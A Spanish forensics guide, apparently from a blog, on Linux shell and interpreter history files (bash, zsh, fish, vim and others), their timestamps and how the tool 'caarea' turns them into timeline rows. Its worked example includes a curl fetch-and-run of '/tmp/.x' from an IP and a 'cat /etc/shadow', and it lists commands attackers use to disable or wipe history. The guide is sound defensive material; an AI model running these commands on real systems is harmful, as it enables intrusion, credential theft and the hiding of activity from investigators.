---
layout: post
title: "Historiales de shell en Linux: qué se tecleó y cuándo se puede fechar"
date: 2026-12-20 10:00:00 +0100
category: artifacts
section: execution
order: 310
lang: es
ref: linux-shell-histories
tags: [linux, history, ejecucion, artefactos]
description: "Los ficheros de historial de bash, zsh, fish, tcsh, intérpretes y vim: dónde están, cuáles llevan hora por comando, qué hora tiene la fila cuando no la llevan y cómo los evitan los atacantes."
comments: true
---

Una shell interactiva guarda los comandos que teclea un usuario en un fichero de su home. Ese fichero responde a una pregunta: **qué comandos tecleó esta cuenta en un terminal**. Es la única fuente habitual de Linux que conserva el texto exacto del comando, con sus tuberías y redirecciones, sin configurar ninguna auditoría. Su punto débil es la hora: muchos historiales no tienen hora por comando.

## Dónde está

| Programa | Fichero | Hora por comando |
|----------|---------|------------------|
| bash | `~/.bash_history` | Solo si `HISTTIMEFORMAT` está definida: una línea `#<epoch>` antes de cada comando |
| zsh | Normalmente `~/.zsh_history` (la ruta es el valor de `HISTFILE`) | Solo con la opción `EXTENDED_HISTORY`: `: <epoch>:<segundos>;<comando>` |
| fish | `~/.local/share/fish/fish_history` | Siempre: `- cmd: <comando>` seguido de `when: <epoch>` |
| tcsh | `~/.history` | Una línea `#+<epoch>` antes de cada comando |
| ksh, ash de BusyBox | `~/.sh_history`, `~/.ash_history` | No |
| python, mysql, psql, sqlite3, node, irb, redis-cli | `~/.python_history`, `~/.mysql_history`, `~/.psql_history`, `~/.sqlite_history`, `~/.node_repl_history`, `~/.irb_history`, `~/.rediscli_history` | No |
| less | `~/.lesshst` | No |
| vim | `~/.viminfo` | caarea no la usa |

Para root el home es `/root`. No hay que instalar nada. El fichero existe desde que la cuenta ha cerrado una sesión interactiva de ese programa.

## Qué registra

| Elemento | Significado |
|----------|-------------|
| Línea de comando | El texto tal como se tecleó, un comando por línea. En zsh, un comando de varias líneas termina cada línea menos la última con una barra invertida |
| `#<epoch>` (bash), `#+<epoch>` (tcsh) | Segundos desde 1970, en **UTC**: cuándo se introdujo el comando |
| `: <epoch>:<segundos>;` (zsh) | Hora de inicio en segundos epoch y cuánto tardó el comando |
| `when: <epoch>` (fish) | Cuándo se introdujo el comando |
| Posición en el fichero | El orden en que se guardaron los comandos |

El fichero no tiene campo de usuario. El usuario es el dueño del home donde está el fichero. Tampoco tiene equipo, directorio de trabajo, código de salida ni terminal.

Los historiales de intérpretes contienen sentencias de ese programa, no comandos de shell. Una línea de `.mysql_history` es una sentencia SQL. `.lesshst` tiene una sección `.search` (patrones buscados) y una sección `.shell` (comandos ejecutados con `!` desde dentro de `less`). `.viminfo` guarda los comandos `:` tecleados en vim y los ficheros editados.

**Cuando no hay hora por comando**, la única hora disponible es la última escritura del fichero. En bash suele ser el momento en que terminó la última sesión que guardó historial. Todos los comandos del fichero son entonces anteriores o iguales a esa hora, y no se puede precisar más.

## Qué se puede afirmar y qué no

Se puede afirmar:

- Que la cuenta tecleó ese texto en una sesión interactiva.
- Con marcas de tiempo: cuándo se introdujo cada comando.
- Sin marcas: el orden de los comandos y que ninguno es posterior a la hora del fichero.

No se puede afirmar:

- Que el comando funcionó. Los errores de tecleo y los comandos fallidos también se guardan.
- Que la lista está completa. bash escribe el fichero cuando la shell termina. Una sesión que sigue abierta, o una shell terminada con `kill -9`, no ha escrito nada.
- Nada sobre la ejecución no interactiva. Un comando enviado con `ssh equipo 'comando'`, un script, una tarea de cron o una webshell no pasan por el historial.
- Que las líneas estén en el orden en que se teclearon entre sesiones. Con dos terminales abiertos a la vez, cada uno guarda sus comandos al salir, así que el orden del fichero no es el orden de tecleo.

Retención: bash conserva `HISTFILESIZE` líneas y descarta las más antiguas. Con `HISTCONTROL=ignorespace` o `ignoreboth`, un comando que empieza por un espacio no se guarda.

Cómo lo evitan los atacantes:

```bash
unset HISTFILE                 # esta sesión no guarda nada
export HISTFILE=/dev/null      # mismo efecto
export HISTSIZE=0              # no conserva comandos en memoria
set +o history                 # deja de registrar desde aquí
history -c                     # vacía la lista en memoria
ln -sf /dev/null ~/.bash_history
```

El fichero es texto plano y pertenece al usuario. También se puede editar o borrar. Un `.bash_history` vacío, ausente o enlazado a `/dev/null` en una cuenta con inicios de sesión es un hallazgo por sí mismo.

## Un ejemplo resuelto

`/home/alice/.bash_history`, con `HISTTIMEFORMAT` definida:

```
#1796247790
curl -s http://198.51.100.7/x -o /tmp/.x
#1796247803
chmod +x /tmp/.x; /tmp/.x
```

`/home/bob/.zsh_history`, sin `EXTENDED_HISTORY`. La última escritura del fichero es del 2026-12-02 a las 22:10:31 UTC:

```
sudo -l
cat /etc/shadow
```

Las filas que escribe caarea:

```csv
"2026-12-02T21:43:10.000000Z","web01","linux:shell:bash_history",0,"live","alice","","curl","bash","alice","",0,"curl -s http://198.51.100.7/x -o /tmp/.x","home/alice/.bash_history",,,,,
"2026-12-02T21:43:23.000000Z","web01","linux:shell:bash_history",0,"live","alice","","chmod","bash","alice","",0,"chmod +x /tmp/.x; /tmp/.x","home/alice/.bash_history",,,,,
"2026-12-02T22:10:31.482117Z","web01","linux:shell:zsh_history",0,"live","bob","","sudo","zsh","bob","",0,"sudo -l","home/bob/.zsh_history",,,,,
"2026-12-02T22:10:31.482117Z","web01","linux:shell:zsh_history",0,"live","bob","","cat","zsh","bob","",0,"cat /etc/shadow","home/bob/.zsh_history",,,,,
```

Cómo leerlas:

- Las dos filas de `alice` tienen horas reales: 21:43:10 y 21:43:23. Se pueden situar entre otros eventos.
- Las dos filas de `bob` comparten una hora, la de la última escritura del fichero. No leas 22:10:31 como el momento en que se ejecutó `cat /etc/shadow`. Léelo como: no más tarde de las 22:10:31.
- `processname` es la primera palabra de la línea. En la segunda fila es `chmod`, pero la línea también ejecuta `/tmp/.x`. Lee siempre `commandline`.
- `subject_username` sale de la ruta: `home/alice`. Un historial fuera de una carpeta `home/<usuario>` o `root` da `unknown`.
- `pid` vale 0 y `parentprocessname` es la shell. Un historial no tiene identificadores de proceso.

## Cómo lo lee caarea

caarea localiza los ficheros por su nombre en cualquier parte de la evidencia.

| `artifact` | Ficheros |
|------------|----------|
| `linux:shell:bash_history` | `.bash_history`, `.sh_history`, `.ash_history`, `.history` (las líneas `#<epoch>` y `#+<epoch>` se usan como hora del comando siguiente) |
| `linux:shell:zsh_history` | `.zsh_history`, extendido o simple |
| `linux:shell:fish_history` | `fish_history` |
| `linux:repl:python_history`, `linux:repl:mysql_history`, `linux:repl:psql_history`, `linux:repl:sqlite_history`, `linux:repl:node_history`, `linux:repl:irb_history`, `linux:repl:redis_history` | Los historiales de intérpretes. `processname` es el intérprete y `commandline` la sentencia |
| `linux:pager:less_history`, `linux:pager:less_shell` | `.lesshst`: búsquedas y comandos ejecutados con `!` |
| `linux:editor:vim_command`, `linux:editor:vim_file_edit` | `.viminfo`: comandos `:` y ficheros editados |

Las filas sin marca de tiempo toman la última escritura del fichero. Esa hora vale lo que valga la recogida: una copia que no conservó las fechas de modificación da la hora de la copia. Las filas iguales en todas las columnas se escriben una sola vez, así que un comando repetido en un historial sin marcas aparece una única vez.

```bash
caarea -d <carpeta> -o timeline.csv
```

El resto de fuentes y opciones está en [caarea: qué se ejecutó en esa máquina](/es/tools/caarea-execution/).

## Referencia rápida

| | |
|---|---|
| **Ubicación** | `~/.bash_history`, `~/.zsh_history`, `~/.local/share/fish/fish_history`, `~/.history`, historiales de intérpretes, `~/.viminfo` |
| **Responde a** | Qué tecleó una cuenta en una sesión interactiva |
| **Hora** | Epoch, UTC, solo con `HISTTIMEFORMAT` (bash) o `EXTENDED_HISTORY` (zsh); siempre en fish y tcsh. En otro caso, la última escritura del fichero |
| **No registra** | Código de salida, directorio de trabajo, comandos no interactivos |
| **Se evita con** | `unset HISTFILE`, `HISTFILE=/dev/null`, `HISTSIZE=0`, `set +o history`, un espacio inicial con `ignorespace` |
| **`artifact` en caarea** | `linux:shell:*`, `linux:repl:*`, `linux:pager:*`, `linux:editor:*` |
